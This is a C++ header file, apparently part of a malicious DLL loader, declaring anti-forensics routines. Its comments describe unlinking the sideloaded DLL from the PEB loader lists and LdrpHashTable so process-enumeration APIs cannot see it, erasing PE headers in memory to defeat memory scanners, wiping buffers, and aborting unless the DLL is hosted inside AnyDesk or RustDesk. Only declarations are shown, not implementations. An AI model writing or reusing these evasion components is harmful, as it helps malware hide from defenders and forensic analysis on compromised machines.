#pragma once
/*
 * scrubber.h – Anti-forensics and safety-check interface.
 *
 * Provides:
 *   - Startup process-name validation (safety abort for AnyDesk / RustDesk).
 *   - Secure buffer wiping.
 *   - PEB module unlinking for the sideloaded DLL.
 *   - PE header erasure in mapped memory.
 */

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>
#include <cstdint>

namespace scrubber {

/*
 * IsAllowedHost – Returns true ONLY when the hosting process is one
 *                 of the expected remote-desktop tools.
 *
 * Currently allowed executables:
 *   - AnyDesk.exe
 *   - RustDesk.exe
 *
 * If the host process is anything else, the loader must NOT proceed.
 */
bool IsAllowedHost();

/*
 * WipeBuffer – Securely zero a buffer and optionally release it.
 *
 * @param buf   Start of the buffer.
 * @param len   Length in bytes.
 * @param free  If true, calls VirtualFree(MEM_RELEASE) after zeroing.
 */
void WipeBuffer(PVOID buf, SIZE_T len, bool free = false);

/*
 * UnlinkFromPeb – Remove a module from the three PEB loader lists
 *                 (InLoadOrderModuleList, InMemoryOrderModuleList,
 *                  InInitializationOrderModuleList) and from the
 *                  LdrpHashTable.
 *
 * @param moduleBase  Base address of the module to unlink.
 *                    If NULL, uses the base address of this DLL.
 *
 * This makes the module invisible to EnumProcessModules, toolhelp32
 * snapshots, and similar enumeration APIs.
 */
void UnlinkFromPeb(PVOID moduleBase = nullptr);

/*
 * EraseHeaders – Overwrite the DOS + NT headers of a mapped image
 *                with zeros to frustrate memory scanners.
 *
 * @param imageBase   Base address of the mapped PE image.
 */
void EraseHeaders(PVOID imageBase);

} /* namespace scrubber */
